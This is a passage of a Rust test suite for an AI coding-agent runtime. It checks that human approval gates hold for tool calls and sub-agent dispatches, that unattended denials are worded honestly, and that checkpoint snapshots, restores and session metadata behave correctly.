                ran: Arc::clone(&ran),
            })
            .unwrap();
        let runtime = AgentRuntime::new(scripted(), registry)
            .with_permission_mode(SharedPermissionMode::new(mode));
        (runtime, ran)
    };
    let parked_ids = |events: &[RuntimeEvent]| -> Vec<String> {
        events
            .iter()
            .filter_map(|event| match event {
                RuntimeEvent::ApprovalRequired { request, .. } => Some(request.call_id.clone()),
                _ => None,
            })
            .collect()
    };

    // AcceptEdits: spawning a writing child is the standing write consent that
    // mode already grants per write, so both dispatches run, in issue order,
    // and nobody is asked.
    let (runtime, ran) = build(PermissionMode::AcceptEdits);
    let mut rx = runtime.submit_user("fan out").await;
    let events = drain(&mut rx).await;
    assert_eq!(ran.load(SeqCst), 2, "both writing dispatches must execute");
    assert_eq!(
        finished_ids(&events),
        vec!["call_1".to_string(), "call_2".to_string()]
    );
    assert!(
        parked_ids(&events).is_empty(),
        "AcceptEdits must not prompt"
    );
    for event in &events {
        if let RuntimeEvent::ToolCallFinished { result, .. } = event {
            assert_eq!(
                result.status,
                ToolResultStatus::Success,
                "a gated dispatch must not degrade into an error: {}",
                result.content.text()
            );
        }
    }

    // Default: the first dispatch parks for a human and nothing runs unasked.
    // Approving it runs that one and parks the second; approving again drains
    // the batch — the serial gate handles the run exactly as it handles one.
    let (runtime, ran) = build(PermissionMode::Default);
    let mut rx = runtime.submit_user("fan out").await;
    let events = drain(&mut rx).await;
    assert_eq!(
        ran.load(SeqCst),
        0,
        "nothing may run before the human answers"
    );
    assert!(finished_ids(&events).is_empty());
    assert_eq!(parked_ids(&events), vec!["call_1".to_string()]);

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let events = drain(&mut rx).await;
    assert_eq!(ran.load(SeqCst), 1);
    assert_eq!(finished_ids(&events), vec!["call_1".to_string()]);
    assert_eq!(parked_ids(&events), vec!["call_2".to_string()]);

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let events = drain(&mut rx).await;
    assert_eq!(ran.load(SeqCst), 2);
    assert_eq!(finished_ids(&events), vec!["call_2".to_string()]);
    assert!(parked_ids(&events).is_empty());
}

/// "Approve for the session" on a sub-agent dispatch is a one-time approve,
/// never a standing consent. A dispatch prompt authorizes what its arguments
/// say — here a writing role — and a remembered `agent` would have covered the
/// *other* kind too: a later `network: true` dispatch, which is its own
/// approval point (README, the `SubAgent` arm), ran with no prompt because the
/// by-name consent is consulted above the Auto egress floor and above the
/// mode. Both the networked dispatch and a second writing dispatch must park
/// exactly as they would with no history.
#[tokio::test]
async fn session_consent_on_an_agent_dispatch_does_not_cover_later_dispatches() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    use std::sync::atomic::Ordering::SeqCst;
    let implementer = r#"{"role":"implementer","task":"land it"}"#;
    let networked = r#"{"role":"explore","network":true,"task":"look it up"}"#;
    let text_turn = |text: &str| {
        vec![
            AgentEvent::TextDelta {
                text: text.to_string(),
            },
            AgentEvent::finish("stop"),
        ]
    };
    let dispatch_turn = |id: &str, arguments: &str| {
        vec![
            AgentEvent::ToolCallDelta {
                delta: indexed_tool_call_delta(0, id, "agent", arguments),
            },
            AgentEvent::finish("tool_calls"),
        ]
    };
    let client = ScriptedClient::new(vec![
        dispatch_turn("call_1", implementer),
        text_turn("ok"),
        dispatch_turn("call_2", networked),
        text_turn("ok"),
        dispatch_turn("call_3", implementer),
        text_turn("ok"),
    ]);
    let ran = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let mut registry = ToolRegistry::new();
    registry
        .register(BarrierAgentTool {
            barrier: Arc::new(tokio::sync::Barrier::new(1)),
            ran: Arc::clone(&ran),
        })
        .unwrap();
    let runtime = AgentRuntime::new(client, registry)
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::Default));
    let parked_ids = |events: &[RuntimeEvent]| -> Vec<String> {
        events
            .iter()
            .filter_map(|event| match event {
                RuntimeEvent::ApprovalRequired { request, .. } => Some(request.call_id.clone()),
                _ => None,
            })
            .collect()
    };

    // Turn 1: the writing dispatch parks; the human answers "a".
    let mut rx = runtime.submit_user("dispatch a writer").await;
    assert_eq!(
        parked_ids(&drain(&mut rx).await),
        vec!["call_1".to_string()]
    );
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::ApprovedForSession).await;
    let events = drain(&mut rx).await;
    assert_eq!(
        ran.load(SeqCst),
        1,
        "\"a\" still approves this one dispatch"
    );
    assert_eq!(finished_ids(&events), vec!["call_1".to_string()]);

    // Turn 2: a networked dispatch is its own approval point — it parks.
    let mut rx = runtime.submit_user("now go online").await;
    let events = drain(&mut rx).await;
    assert_eq!(
        parked_ids(&events),
        vec!["call_2".to_string()],
        "a networked dispatch must prompt even after \"a\" on a writing dispatch"
    );
    assert_eq!(
        ran.load(SeqCst),
        1,
        "nothing may run before the human answers"
    );
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    assert_eq!(
        finished_ids(&drain(&mut rx).await),
        vec!["call_2".to_string()]
    );

    // Turn 3: even the same kind of dispatch parks again — "a" recorded nothing.
    let mut rx = runtime.submit_user("dispatch another writer").await;
    let events = drain(&mut rx).await;
    assert_eq!(
        parked_ids(&events),
        vec!["call_3".to_string()],
        "a sub-agent dispatch is never a standing consent"
    );
    assert_eq!(ran.load(SeqCst), 2);
}

/// A failed snapshot still delivers the completed turn on its event stream.
#[cfg(unix)]
#[tokio::test]
async fn snapshot_failure_warns_and_the_turn_still_runs_observed() {
    use std::os::unix::fs::PermissionsExt;
    let workspace = tempfile::tempdir().unwrap();
    std::fs::write(workspace.path().join("keep.txt"), "v1").unwrap();
    let locked = workspace.path().join("locked");
    std::fs::create_dir(&locked).unwrap();
    std::fs::write(locked.join("inner.txt"), "hidden").unwrap();
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();

    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "hello".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let mut warnings = Vec::new();
    let runtime = AgentRuntime::new(client, ToolRegistry::new())
        .with_checkpoints(workspace.path(), &mut warnings);
    assert!(warnings.is_empty(), "{warnings:?}");
    let mut rx = runtime.submit_user("go").await;
    let events = drain(&mut rx).await;
    // Restore first so tempdir cleanup succeeds whatever the assertions say.
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o755)).unwrap();

    // Root ignores the permission bits: the snapshot then simply succeeds and
    // the failure path is not exercised on this host.
    if events
        .iter()
        .any(|event| matches!(event, RuntimeEvent::CheckpointCreated { .. }))
    {
        let ran_as_root = unsafe { libc::geteuid() } == 0;
        assert!(ran_as_root, "snapshot must fail on an unreadable subtree");
        return;
    }
    assert!(
        events.iter().any(|event| matches!(
            event,
            RuntimeEvent::Warning { message } if message.contains("after_turn")
        )),
        "the failed snapshot must be surfaced as a warning: {events:?}"
    );
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::Error { .. })),
        "a degradation the turn survives must not be reported as terminal: {events:?}"
    );
    assert!(
        events.iter().any(|event| matches!(
            event,
            RuntimeEvent::AssistantDelta { text, .. } if text == "hello"
        )),
        "the model loop must still run on the observed channel: {events:?}"
    );
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::TurnFinished { .. })),
        "the turn must finish on the same channel: {events:?}"
    );
}

#[tokio::test]
async fn deny_path_records_denied_tool_message_and_continues() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("please echo").await;
    drain(&mut rx).await;

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Denied).await;
    let events = drain(&mut rx).await;

    let denied = events.iter().find_map(|event| match event {
        RuntimeEvent::ToolCallFinished { result, .. } => Some(result),
        _ => None,
    });
    let denied = denied.expect("expected ToolResult on deny path");
    assert_eq!(denied.status, ToolResultStatus::Denied);

    let messages = runtime.session_messages().await;
    assert!(messages.iter().any(
        |m| matches!(m.role, crate::message::Role::Tool) && m.content.text().contains("denied")
    ));
}

/// An unattended denial (the sub-agent auto-decider) carries its real reason,
/// which must replace the stock "denied by user" text end to end: no user saw
/// the prompt, and a child told that a human refused stops asking for things
/// the parent could re-dispatch.
#[tokio::test]
async fn unattended_denial_note_replaces_the_denied_by_user_text() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("please echo").await;
    drain(&mut rx).await;

    let note = "Denied by sub-agent policy (no user saw this request): test note.";
    let mut rx = submit_pending_approval_with_denial_note(
        &runtime,
        ApprovalDecision::Denied,
        Some(note.to_string()),
    )
    .await;
    let events = drain(&mut rx).await;

    let denied = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::ToolCallFinished { result, .. } => Some(result),
            _ => None,
        })
        .expect("expected ToolResult on deny path");
    assert_eq!(denied.status, ToolResultStatus::Denied);
    assert_eq!(
        denied.content.text(),
        note,
        "the note must replace the stock text verbatim"
    );

    let messages = runtime.session_messages().await;
    assert!(
        messages
            .iter()
            .any(|m| matches!(m.role, crate::message::Role::Tool) && m.content.text() == note),
        "the recorded tool message must carry the note, not 'denied by user'"
    );
}

/// The note the UNATTENDED top-level runs hand that same plumbing.
///
/// `-p`, `serve --approval-mode autonomous` and the eval harness all deny
/// prompts with nobody in the loop, and all three used to submit a bare
/// `Denied` — so the model read "Tool call denied by user.", or, for a write
/// root, "User declined the write-root request for '<path>'. Do not request
/// this path again." Both are statements about a human who was never there,
/// and the sub-agent gate exists because that teaches the model the wrong
/// next move.
///
/// Root grants get their own text because their recovery differs: no
/// `auto_allow` entry and no permission mode pre-approves one (the gate
/// refuses them in every mode, `yolo` included), so the generic advice would
/// point at knobs that cannot help.
#[test]
fn the_unattended_note_tells_the_model_no_human_was_asked() {
    let request = |tool_name: &str| ApprovalRequest {
        approval_id: crate::ApprovalId::new(),
        authority: crate::ApprovalAuthority::AutomaticAllowed,
        call_id: "call_1".to_string(),
        tool_name: tool_name.to_string(),
        description: "d".to_string(),
        arguments: serde_json::json!({}),
        risk_level: crate::execution_policy::RiskLevel::High,
        requires_sandbox: false,
        network: false,
        justification: None,
        resolved_target: None,
        read_only: false,
        matched_rule: None,
        preview: None,
        safety_notes: Vec::new(),
    };

    let generic = unattended_denial_note(&request("shell"));
    let root_grant = unattended_denial_note(&request(crate::root_grant::REQUEST_WRITE_ROOT_TOOL));

    for note in [&generic, &root_grant] {
        assert!(
            note.contains("no user saw this request"),
            "an unattended denial must not read as a human refusal: {note}"
        );
        assert!(
            !note.contains("User declined"),
            "the stock human-refusal wording must not survive: {note}"
        );
    }
    // Each names the recovery that exists for it, and only that one.
    assert!(
        generic.contains("approval.auto_allow") && generic.contains("permission mode"),
        "the generic note must name the knobs that grant capability: {generic}"
    );
    assert!(
        root_grant.contains("--add-dir") && !root_grant.contains("approval.auto_allow"),
        "a write root is granted by --add-dir and by nothing else: {root_grant}"
    );
    assert_ne!(generic, root_grant);
}

#[tokio::test]
async fn plain_response_yields_assistant_message_and_finish() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "hello".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    let messages = runtime.session_messages().await;
    assert_eq!(messages.len(), 2);
    assert_eq!(messages[1].content.text(), "hello");
    assert!(messages[1].tool_calls.is_empty());
}

#[tokio::test]
async fn plain_response_emits_structured_lifecycle_events() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ReasoningDelta {
            text: "thinking".to_string(),
        },
        AgentEvent::TextDelta {
            text: "hello".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    let turn_id = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::TurnStarted { turn_id, prompt } => {
                assert_eq!(prompt, "hi");
                Some(turn_id.clone())
            }
            _ => None,
        })
        .expect("turn started event");
    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::SessionUpdated {
            message_count: 1,
            current_turn_id: Some(id),
            ..
        } if id == &turn_id
    )));
    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::ReasoningDelta { turn_id: id, text }
            if id == &turn_id && text == "thinking"
    )));
    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::AssistantDelta { turn_id: id, text }
            if id == &turn_id && text == "hello"
    )));
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { turn_id: id, .. }) if id == &turn_id
    ));
}

#[tokio::test]
async fn tool_turn_emits_structured_tool_and_approval_events() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("please echo").await;
    let first = drain(&mut rx).await;
    let turn_id = first
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::TurnStarted { turn_id, .. } => Some(turn_id.clone()),
            _ => None,
        })
        .expect("turn started");

    assert!(first.iter().any(|event| matches!(
        event,
        RuntimeEvent::ToolCallUpdated {
            turn_id: id,
            tool_call_id,
            arguments_delta: Some(delta),
        } if id == &turn_id && tool_call_id.as_str() == "call_1" && delta.contains("hi")
    )));
    assert!(first.iter().any(|event| matches!(
        event,
        RuntimeEvent::ToolCallStarted {
            turn_id: id,
            tool_call_id,
            tool_name,
            ..
        } if id == &turn_id && tool_call_id.as_str() == "call_1" && tool_name == MockEchoTool::NAME
    )));
    assert!(first.iter().any(|event| matches!(
        event,
        RuntimeEvent::ApprovalRequired {
            turn_id: Some(id),
            tool_call_id: Some(tool_id),
            ..
        } if id == &turn_id && tool_id.as_str() == "call_1"
    )));

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let second = drain(&mut rx).await;
    assert!(matches!(
        second.first(),
        Some(RuntimeEvent::ApprovalResolved {
            turn_id: Some(id),
            tool_call_id,
            decision: ApprovalDecision::Approved,
        }) if id == &turn_id && tool_call_id.as_str() == "call_1"
    ));
    assert!(second.iter().any(|event| matches!(
        event,
        RuntimeEvent::ToolCallFinished {
            turn_id: Some(id),
            tool_call_id,
            result,
        } if id == &turn_id
            && tool_call_id.as_str() == "call_1"
            && result.status == ToolResultStatus::Success
    )));
}

#[tokio::test]
async fn tool_call_updates_reuse_stable_id_for_delta_fragments_without_id() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: ToolCallDelta {
                index: Some(0),
                id: Some("call_1".to_string()),
                call_type: Some("function".to_string()),
                function: Some(FunctionCallDelta {
                    name: Some(MockEchoTool::NAME.to_string()),
                    arguments: Some(r#"{"message":"hel"#.to_string()),
                }),
            },
        },
        AgentEvent::ToolCallDelta {
            delta: ToolCallDelta {
                index: Some(0),
                id: None,
                call_type: None,
                function: Some(FunctionCallDelta {
                    name: None,
                    arguments: Some(r#"lo"}"#.to_string()),
                }),
            },
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("please echo").await;
    let events = drain(&mut rx).await;
    let updated_ids = events
        .iter()
        .filter_map(|event| match event {
            RuntimeEvent::ToolCallUpdated { tool_call_id, .. } => Some(tool_call_id.as_str()),
            _ => None,
        })
        .collect::<Vec<_>>();

    assert_eq!(updated_ids, vec!["call_1", "call_1"]);
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::ApprovalRequired { .. })
    ));
}

#[tokio::test]
async fn invalid_tool_arguments_error_keeps_turn_id() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"unterminated""#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("please echo").await;
    let events = drain(&mut rx).await;
    let turn_id = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::TurnStarted { turn_id, .. } => Some(turn_id.clone()),
            _ => None,
        })
        .expect("turn started");

    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::Error {
            turn_id: Some(id),
            ..
        } if id == &turn_id
    )));
}

#[test]
fn runtime_event_serializes_structured_turn_started() {
    let event = RuntimeEvent::TurnStarted {
        turn_id: TurnId("turn_test".to_string()),
        prompt: "hello".to_string(),
    };
    let json = serde_json::to_value(event).unwrap();
    assert_eq!(json["type"], "turn_started");
    assert_eq!(json["turn_id"], "turn_test");
    assert_eq!(json["prompt"], "hello");
}

#[tokio::test]
async fn unknown_model_rejects_a_turn_before_persisting_or_requesting() {
    let workspace = tempfile::tempdir().unwrap();
    let requests = Arc::new(Mutex::new(Vec::new()));
    let config = AgentConfig {
        model: "unrecognized-model-value".into(),
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_new_session(
        CapturingClient {
            scripts: Mutex::new(vec![ok_turn()]),
            requests: requests.clone(),
        },
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &config,
    )
    .unwrap()
    .with_checkpoints(workspace.path(), &mut Vec::new());
    let session_id = runtime.session_id().await.unwrap();
    let sessions = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let before = sessions.load(&session_id).unwrap();

    let mut turn = runtime.start_turn("keep this out of history").await;
    assert!(matches!(
        turn.recv().await,
        Some(RuntimeEvent::Error { message, .. })
            if message.contains("provider.model") && !message.contains(&config.model)
    ));
    assert!(turn.recv().await.is_none());
    assert_eq!(turn.outcome().unwrap().reason, FinishReason::Failed);
    assert!(runtime.live_turn_id().await.is_none());
    assert_eq!(runtime.session_messages().await.len(), 1);
    let after = sessions.load(&session_id).unwrap();
    assert_eq!(before.entries.len(), after.entries.len());
    assert!(
        runtime
            .checkpoints
            .as_ref()
            .unwrap()
            .list()
            .unwrap()
            .is_empty()
    );
    assert!(requests.lock().unwrap().is_empty());
}

#[tokio::test]
async fn turn_snapshots_emit_checkpoint_events() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "done".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default())
        .with_checkpoints(workspace.path(), &mut Vec::new());

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    let checkpoints: Vec<&str> = events
        .iter()
        .filter_map(|event| match event {
            RuntimeEvent::CheckpointCreated { label, .. } => Some(label.as_str()),
            _ => None,
        })
        .collect();
    assert_eq!(checkpoints, vec!["after_turn"]);
}

#[cfg(any(target_os = "macos", target_os = "linux"))]
#[tokio::test]
#[expect(deprecated, reason = "verify the legacy in-place restore contract")]
async fn unchanged_rounds_share_files_but_restore_their_own_transcripts_after_resume() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().canonicalize().unwrap();
    let file = workspace.join("manual");
    std::fs::write(&file, "old").unwrap();
    let config = AgentConfig::builtin();
    let runtime = AgentRuntime::with_new_session(
        ScriptedClient::new(vec![ok_turn()]),
        ToolRegistry::default(),
        "system",
        &workspace,
        &config,
    )
    .unwrap()
    .with_checkpoints(&workspace, &mut Vec::new());
    let session = runtime.session_id().await.unwrap();
    drain(&mut runtime.submit_user("first question").await).await;
    runtime.shutdown().await;

    let sessions = crate::JsonSessionStore::for_workspace(&workspace).unwrap();
    let record = sessions.load(&session).unwrap();
    let runtime = AgentRuntime::from_session_record(
        ScriptedClient::new(vec![ok_turn(), ok_turn()]),
        ToolRegistry::default(),
        record,
        crate::JsonSessionStore::for_workspace(&workspace).unwrap(),
        config,
    )
    .with_checkpoints(&workspace, &mut Vec::new());
    let events = drain(&mut runtime.submit_user("second question").await).await;
    let shared = events
        .iter()
        .find_map(|event| match event {
            RuntimeEvent::CheckpointCreated { id, .. } => Some(id.clone()),
            _ => None,
        })
        .unwrap();
    let old_time = std::fs::metadata(&file).unwrap().modified().unwrap();
    std::fs::write(&file, "new").unwrap();
    std::fs::File::options()
        .write(true)
        .open(&file)
        .unwrap()
        .set_modified(old_time)
        .unwrap();
    drain(&mut runtime.submit_user("after an editor save").await).await;
    runtime.shutdown().await;

    let cancel = CancellationToken::new();
    let points = sessions.restore_points(&session, &cancel).unwrap();
    assert_eq!(points.len(), 3);
    assert_eq!(shared, points[1].id);
    assert_ne!(points[0].id, shared);
    assert_eq!(points[0].id.storage_id(), shared.storage_id());
    assert_ne!(points[2].id.storage_id(), shared.storage_id());
    assert_eq!(
        crate::CheckpointStore::new(&workspace)
            .unwrap()
            .list()
            .unwrap()
            .len(),
        2
    );
    for (i, point) in points.iter().enumerate() {
        let round = i + 1;
        let fork = sessions
            .prepare_restore(&session, &point.id.0, &cancel)
            .unwrap();
        assert_eq!(fork.point.round, round);
        assert_eq!(fork.record().turns.len(), round);
        assert_eq!(
            std::fs::read(fork.record().workspace.join("manual")).unwrap(),
            if round == 3 { b"new" } else { b"old" }
        );
        let numbered = sessions
            .session_at_checkpoint(&session, &round.to_string(), &cancel)
            .unwrap()
            .0;
        assert_eq!(&numbered, point);
    }
    crate::CheckpointStore::new(&workspace)
        .unwrap()
        .restore(&shared)
        .unwrap();
    assert_eq!(std::fs::read(file).unwrap(), b"old");
}

#[tokio::test]
async fn persistent_runtime_records_checkpoint_metadata() {
    let workspace = tempfile::tempdir().unwrap();
    let canonical = workspace.path().canonicalize().unwrap();
    let path = workspace.path().join("example.txt");
    std::fs::write(&path, "before").unwrap();
    let cache = workspace.path().join(".turbo/cache");
    std::fs::create_dir_all(&cache).unwrap();
    std::fs::write(cache.join("artifact"), vec![0; 4096]).unwrap();
    let started = Arc::new(tokio::sync::Notify::new());
    let release = Arc::new(tokio::sync::Notify::new());
    let mut tools = ToolRegistry::default();
    tools
        .register(BlockingEchoTool {
            started: Arc::clone(&started),
            release: Arc::clone(&release),
        })
        .unwrap();
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("tool", AutoEchoTool::NAME, "{}"),
            },
            AgentEvent::finish("tool_calls"),
        ],
        ok_turn(),
        vec![AgentEvent::Error {
            message: "provider refused".into(),
        }],
    ]);
    let runtime = AgentRuntime::with_new_session(
        client,
        tools,
        "system",
        &canonical,
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap()
    .with_checkpoints(workspace.path(), &mut Vec::new());
    let session_id = runtime.session_id().await.expect("session id");

    let mut rx = runtime.submit_user("hi").await;
    started.notified().await;
    std::fs::write(&path, "at the end of the first turn").unwrap();
    release.notify_one();
    drain(&mut rx).await;
    std::fs::write(&path, "between turns").unwrap();
    let mut rejected = runtime.submit_user("rejected").await;
    drain(&mut rejected).await;
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    let turn_id = &record.turns[0].id;
    assert!(
        record
            .entries
            .iter()
            .filter(
                |entry| !matches!(entry.kind, crate::session_entry::EntryKind::System { .. })
                    && entry.unsent.is_none()
            )
            .all(|entry| entry.turn_id.as_ref() == Some(turn_id))
    );
    let [checkpoint] = &record.checkpoints[..] else {
        panic!("expected one checkpoint for the successful turn");
    };
    assert_eq!(&checkpoint.turn_id, turn_id);
    assert_eq!(checkpoint.label, "after_turn");
    let expected_bytes = Some("at the end of the first turn".len() as u64);
    assert_eq!(checkpoint.logical_bytes, expected_bytes);
    let points = store
        .restore_points(&session_id, &CancellationToken::new())
        .unwrap();
    assert_eq!(points[0].logical_bytes, expected_bytes);
    let snapshot = workspace
        .path()
        .join(".deep-code/checkpoints")
        .join(&checkpoint.id.0);
    assert_eq!(
        std::fs::read_to_string(snapshot.join("example.txt")).unwrap(),
        "at the end of the first turn"
    );
}

/// Restore must refuse while a turn is in flight: rewinding the workspace under
/// a live turn lets its remaining tool writes land on top of the rollback.
#[tokio::test]
#[expect(deprecated, reason = "verify the legacy in-place restore contract")]
async fn restore_refuses_while_a_turn_is_in_progress() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "done".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap()
    .with_checkpoints(workspace.path(), &mut Vec::new());

    let (id, _) = runtime
        .checkpoints
        .as_ref()
        .unwrap()
        .snapshot_created("before_turn")
        .unwrap();

    // Restore is fine before any turn starts.
    assert!(
        runtime.restore_checkpoint(id.clone()).await.is_ok(),
        "restore must work when no turn is live"
    );

    // A turn is now live (bookkeeping started, loop not driven).
    runtime.begin_turn("do a thing").await.unwrap();
    let refused = runtime.restore_checkpoint(id).await;
    assert!(
        refused.is_err(),
        "restore must refuse while a turn is in progress"
    );
    assert!(
        refused
            .unwrap_err()
            .to_string()
            .contains("turn is in progress"),
        "the refusal must name the reason"
    );
}

/// The session's checkpoint metadata is capped at the same number of entries
/// the disk store keeps. It used to grow without bound, so every session longer
/// than the cap carried records for snapshots `prune_old_snapshots` had already
/// deleted — and `hydrate_history` renders each of those on resume with a
/// `/restore <id>` hint that can only fail.
#[tokio::test]
async fn checkpoint_metadata_is_capped_like_the_snapshot_store() {
    let workspace = tempfile::tempdir().unwrap();
    let turn = || {
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ]
    };
    let client = ScriptedClient::new(vec![turn(), turn(), turn(), turn()]);
    let mut config = crate::config::AgentConfig::builtin();
    config.checkpoint_max_snapshots = 2;
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &config,
    )
    .unwrap()
    .with_checkpoints(workspace.path(), &mut Vec::new());
    let session_id = runtime.session_id().await.expect("session id");

    for prompt in ["one", "two", "three", "four"] {
        let mut rx = runtime.submit_user(prompt).await;
        drain(&mut rx).await;
    }
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    assert_eq!(
        record.checkpoints.len(),
        2,
        "metadata must track the snapshot cap, got {:?}",
        record
            .checkpoints
            .iter()
            .map(|checkpoint| checkpoint.id.0.as_str())
            .collect::<Vec<_>>()
    );
    // And it kept the NEWEST two — the ones still on disk.
    let on_disk = crate::checkpoint::CheckpointStore::new(workspace.path())
        .unwrap()
        .list()
        .unwrap();
    for checkpoint in &record.checkpoints {
        assert!(
            on_disk.contains(&checkpoint.id),
            "{} is recorded but no longer on disk",
            checkpoint.id.0
        );
    }
}

/// The prompt-prefix indicator must read "stable" in the case the rest of this
/// crate works to guarantee: appending a turn leaves every earlier wire message
/// byte-identical (`appending_entries_preserves_wire_prefix` pins that), so the
/// provider's cache keeps hitting. The old fingerprint hashed
/// `messages[..len - 1]` and compared turn N's against turn N+1's — two
/// different-length histories, never equal — so `Stable` was unreachable and
/// `/status` said "prefix changed" on every turn after the first.
#[tokio::test]
async fn an_appended_turn_reports_a_stable_prefix() {
    let turn = || {
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ]
    };
    let client = ScriptedClient::new(vec![turn(), turn(), turn()]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    let mut seen = Vec::new();
    for prompt in ["one", "two", "three"] {
        let mut rx = runtime.submit_user(prompt).await;
        for event in drain(&mut rx).await {
            if let RuntimeEvent::TurnFinished {
                telemetry: Some(telemetry),
                ..
            } = event
            {
                seen.push(telemetry.prefix_status);
            }
        }
    }
    assert_eq!(
        seen,
        vec![
            PrefixStatus::FirstTurn,
            PrefixStatus::Stable,
            PrefixStatus::Stable
        ]
    );
}

/// And it must still say `Changed` when the prefix really is rewritten.
/// Compaction is the one thing in the runtime that does that, and it no longer
/// needs a reset of its own to be reported honestly.
#[tokio::test]
async fn a_compacted_prefix_reports_changed() {
    let turn = || {
        vec![
            AgentEvent::TextDelta {
                text: "ok".to_string(),
            },
            AgentEvent::finish("stop"),
        ]
    };
    const TURNS: usize = 8;
    // Each turn may also ask the model for a compaction summary.
    let client = ScriptedClient::new((0..TURNS * 2).map(|_| turn()).collect());
    let mut config = crate::config::AgentConfig::builtin();
    // Low enough that compaction fires as soon as there are enough entries to
    // archive (`compact_entries` keeps a five-entry tail, so that takes a few
    // turns however low the threshold is).
    config.compaction_threshold = Some(1);
    let runtime = AgentRuntime::with_config(client, ToolRegistry::default(), config);

    let mut compacted_turns = 0usize;
